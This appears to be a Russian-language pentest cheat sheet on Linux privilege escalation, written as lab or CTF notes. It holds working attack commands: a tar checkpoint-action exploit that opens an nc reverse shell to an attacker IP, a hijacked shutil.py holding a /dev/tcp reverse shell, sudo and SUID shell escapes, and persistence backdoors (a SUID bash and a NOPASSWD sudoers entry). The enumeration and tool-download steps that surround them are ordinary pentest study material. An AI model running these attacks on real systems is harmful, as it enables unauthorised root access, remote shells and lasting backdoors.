[← назад](README.md)

# Linux Privilege Escalation

## 1. Ручная энумерация системы

### Идентификация системы
```bash
hostname
```
Значение может быть сброшено/бессмысленным, но иногда прямо выдаёт роль
машины в сети (например `SQL-PROD-01`).
```bash
uname -a
```
Версия ядра — искать известные kernel-эксплойты под неё.
```bash
cat /proc/version
```
Версия ядра + иногда инфа о компиляторе (GCC), которым оно собрано.
```bash
cat /etc/issue
```
Ещё один источник версии ОС (как и `uname`/`/proc/version` — может быть
подделан, поэтому смотреть все источники сразу).

### Процессы
```bash
ps                 # процессы текущей оболочки
ps -A               # все процессы
ps axjf              # дерево процессов
ps aux               # все процессы всех юзеров + кто запустил (a=all, u=user, x=без tty)
```
Колонки `ps`: `PID` (id процесса), `TTY` (терминал), `TIME` (CPU-время, не
аптайм), `CMD` (команда/бинарник, без аргументов).

### Переменные окружения
```bash
env
```
Смотреть `PATH` — если там есть компилятор/интерпретатор (например
Python) или перезаписываемая директория — потенциал для code execution /
PATH hijacking (см. ниже).

### Права sudo
```bash
sudo -l
```
Список команд, которые текущий юзер может запускать от root через sudo —
см. раздел «3. Эксплуатация sudo/SUID» ниже.

### Скрытые файлы
```bash
ls -la
```
Всегда с `-la` — иначе легко пропустить скрытый файл вроде `.secret.txt`.

### Текущий юзер / другие юзеры
```bash
id
id <username>        # то же самое, но для другого пользователя
```

### Список пользователей системы
```bash
cat /etc/passwd
cut -d: -f1 /etc/passwd                 # только имена — для brute force листов
grep home /etc/passwd                   # только реальные юзеры (с домашней папкой), без системных
```

### История команд
```bash
history
cat ~/.bash_history
```
Иногда там остаются пароли/команды с кредами, введённые ранее.

### Сеть — интерфейсы и маршруты
```bash
ifconfig
ip addr
ip route
```
Проверить, не является ли машина точкой пивота в другую сеть (несколько
интерфейсов, например `eth0`/`tun0`/`tun1`).

### Сеть — соединения (netstat)
```bash
netstat -a            # все сокеты (слушающие + установленные)
netstat -at            # только TCP
netstat -au            # только UDP
netstat -l             # порты в режиме LISTEN
netstat -s             # статистика по протоколам
netstat -tp            # соединения + имя сервиса + PID
netstat -tlp           # слушающие порты + сервис + PID
netstat -i             # статистика по интерфейсам
netstat -ano           # all sockets, no name resolution, timers (частый вариант из write-up'ов)
```
Процесс, которым владеет другой юзер, в выводе `netstat` может не
показывать PID/имя программы без повышенных прав — с root'а эта колонка
раскрывается.

### find — поиск файлов и потенциальных векторов privesc
```bash
# поиск по имени
find . -name flag1.txt
find /home -name flag1.txt
find / -type d -name config

# права доступа
find / -type f -perm 0777                  # файлы, доступные всем на r/w/x
find / -perm a=x                            # исполняемые файлы
find / -perm -u=s -type f 2>/dev/null       # SUID-бит (см. раздел ниже)

# владелец, время изменения/доступа, размер
find /home -user frank
find / -mtime 10                            # изменён за последние 10 дней
find / -atime 10                            # открыт за последние 10 дней
find / -cmin -60                            # изменён за последний час
find / -amin -60                            # открыт за последний час
find / -size 50M
find / -size +100M                          # больше 100 MB (+/- работают как операторы сравнения)

# writable/executable директории (три эквивалентных варианта)
find / -writable -type d 2>/dev/null
find / -perm -222 -type d 2>/dev/null
find / -perm -o w -type d 2>/dev/null
find / -perm -o x -type d 2>/dev/null       # world-executable директории

# доступные языки/компиляторы на хосте
find / -name perl*
find / -name python*
find / -name gcc*

# принадлежность группе — файлы доступны всем членам нестандартной группы
# (например "users"), в которую входит текущий юзер — проверить через `id`
find / -type f -group users 2>/dev/null
```
`find` часто сыплет ошибками доступа в stderr — почти всегда стоит
добавлять `-type f 2>/dev/null` (или просто `2>/dev/null`) для чистого
вывода.

## 2. Автоматизированные инструменты энумерации
Экономят время, но могут пропустить какой-то вектор — не заменяют ручной
просмотр полностью. Какой инструмент запустится, зависит от окружения
цели (например Python-скрипт не запустится, если на хосте нет Python) —
стоит знать несколько, а не полагаться на один.

| Инструмент | Репозиторий |
|---|---|
| LinPEAS | https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS |
| LinEnum | https://github.com/rebootuser/LinEnum |
| LES (Linux Exploit Suggester) | https://github.com/mzet-/linux-exploit-suggester |
| Linux Smart Enumeration (lse) | https://github.com/diego-treitos/linux-smart-enumeration |
| Linux Priv Checker | https://github.com/linted/linuxprivchecker |

Типовой запуск (доставка через локальный HTTP-сервер, см. также
[Foothold → доставка файлов](../05-foothold/README.md)):
```bash
# на атакующей машине
python -m http.server

# на цели
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# таргетированный запуск по конкретным секциям (быстрее, меньше шума,
# если известно, что именно искать):
./linpeas.sh -o system_information,container,cloud,procs_crons_timers_srvcs_sockets,users_information,software_information,interesting_perms_files,interesting_files,api_keys_regex

# LinEnum
wget http://<attacker-ip>:8000/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh -t                      # -t = thorough

# Linux Exploit Suggester
wget http://<attacker-ip>:8000/les.sh
chmod +x les.sh
./les.sh

# Linux Smart Enumeration
wget http://<attacker-ip>:8000/lse.sh
chmod +x lse.sh
./lse.sh -l1                         # уровень детализации 0/1/2
```

## 3. Эксплуатация sudo/SUID

sudo-права → GTFOBins (см. вывод `sudo -l` из раздела 1). Если разрешён
редактор/интерпретатор без ограничений — смотреть
[GTFOBins](https://gtfobins.github.io/) под конкретный бинарник. Примеры из
практики:
```bash
sudo vim
# внутри:
:!bash

sudo less /etc/profile
# !/bin/bash   (escape внутри pager'а)

sudo less /etc/shadow
# тот же escape (!/bin/bash) даёт root-шелл; работает при наличии sudo
# на less — для чтения shadow напрямую даже escape не обязателен,
# достаточно `sudo less /etc/shadow`

nmap --interactive
# внутри:
!sh
```
Каждый найденный бинарник — проверять в GTFOBins на известный способ
эскалации через SUID. Условие во всех этих случаях одинаковое: нужны либо
`sudo`-права на конкретный бинарник (`sudo -l`), либо SUID-бит на нём (см.
ниже), и сам бинарник должен иметь известный shell-escape в GTFOBins.

GNU `tar` через `--checkpoint-action` — если разрешён `sudo tar` (или `tar`
запускается с root через cron/скрипт из контролируемого атакующим
каталога):
```bash
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1| nc <attacker-ip> <port> >/tmp/f" > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1
# sudo tar -c *   (аргумент создания архива подхватит файлы с "--" как опции tar)
```

GNU `zip` через `--unzip-command` (если разрешён `sudo zip`):
```bash
sudo zip 1.zip /etc/hosts -T --unzip-command="sh -c /bin/bash"
```
`-T` заставляет zip протестировать архив указанной "unzip"-командой сразу
после создания — в неё подставляется произвольная команда.

`vim`, собранный с поддержкой Python (если `sudo vim` или SUID на нём):
```bash
./vim -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```
Эквивалент классического `:!bash`, но через Python API — `os.setuid(0)`
отработает, только если vim уже выполняется с эффективным root (через
sudo/SUID), просто даёт более стабильный интерактивный shell.

SUID/SGID бинарники:
```bash
find / -perm -4000 -type f 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} + 2>/dev/null
```

## 4. Capabilities (альтернатива SUID)
```bash
getcap -r / 2>/dev/null
```
Linux capabilities дают бинарнику конкретную привилегию (например,
`cap_setuid+ep`) без полного SUID-бита — так же проверяется по GTFOBins
(раздел Capabilities) под найденный бинарник и capability.

## 5. Writable-файлы, cron, PATH
```bash
find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
```

Полный чек-лист того, что смотреть по cron (не только `/etc/crontab`):
```bash
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.{hourly,daily,weekly,monthly}/
crontab -l                           # cron текущего юзера
crontab -u root -l 2>/dev/null       # cron root (сработает, только если
                                      # уже есть права на чтение чужого crontab)
find / -writable -path "*cron*" 2>/dev/null
```
Если ни один из файлов выше не показал ничего интересного (задание может
быть настроено через systemd timer, `anacron`, или это cron другого юзера
без прав на чтение) — запустить `pspy64`
(https://github.com/DominicBreuker/pspy): он не читает конфиги, а
**наблюдает за запускаемыми процессами в реальном времени** без нужды в
root. Запустить и подождать минуту-две — команды, запускаемые от root по
расписанию, будут видны в выводе с полным путём и аргументами, даже если
само задание нигде "легально" не видно.

Если в `/etc/crontab`/`cron.d` обнаружен job, запускающий скрипт, в
который можно писать (или сам скрипт запускается относительным путём, и
можно подложить свою версию раньше в `$PATH`) — это прямой privesc до
пользователя, от которого выполняется cron:
```bash
chmod 777 backup.sh   # если скрипт принадлежит привилегированному юзеру,
                       # но доступен на запись — дописать в него reverse shell
export PATH=/tmp:$PATH
echo $PATH             # проверить, что /tmp теперь ищется первым — если
                        # cron/скрипт вызывает команды без полного пути
                        # (например просто `cp`, а не `/bin/cp`), можно
                        # подложить свой исполняемый файл с тем же именем в /tmp
```

## 6. Закрепление после получения root (не privesc сам по себе)
Эти шаги применяются **после** того, как root уже получен — чтобы не
терять доступ при потере текущей сессии/шелла:
```bash
chmod u+s /bin/bash                                  # SUID-бэкдор: bash -p даст root-шелл обратно
echo "deku ALL=NOPASSWD: ALL" >> /etc/sudoers         # добавить беспарольный sudo текущему юзеру
```
Делать это нужно только при наличии уже root-доступа и только в рамках
разрешённого теста/лабы — это persistence, а не способ получить
привилегии впервые.

## 7. Перехват через перезаписываемые Python-модули/PATH
Если непривилегированный скрипт запускается от имени другого пользователя
через `sudo -u <user> python3 <script>` и в PATH можно подложить свой модуль
(например, `shutil.py`, который импортируется этим скриптом) —
подмена модуля даёт code execution от имени целевого юзера:
```bash
echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'\")" > /usr/lib/python3.8/shutil.py
```

## 8. Python os.setuid (если процесс/бинарник даёт запуск python с root)
```python
import os
os.setuid(0)
os.system('whoami')
os.system('sh')
```

## 9. Password/key hunting
```bash
cat ~/.bash_history
find / -iname "*.txt" -o -iname "*config*" -o -iname 's3cr3t' 2>/dev/null | grep -vi proc
cat /etc/crontab; ls -la /etc/cron.d/
```

## Доп. материалы
- [GTFOBins](https://gtfobins.github.io/) — основной справочник по
  privesc/escape через конкретные бинарники (sudo/SUID/capabilities).
- [Linux Privilege Escalation — Python](https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/python-privilege-escalation) —
  подробнее про векторы через Python (библиотечный hijack, `os.setuid`,
  запуск от root и т.п.).
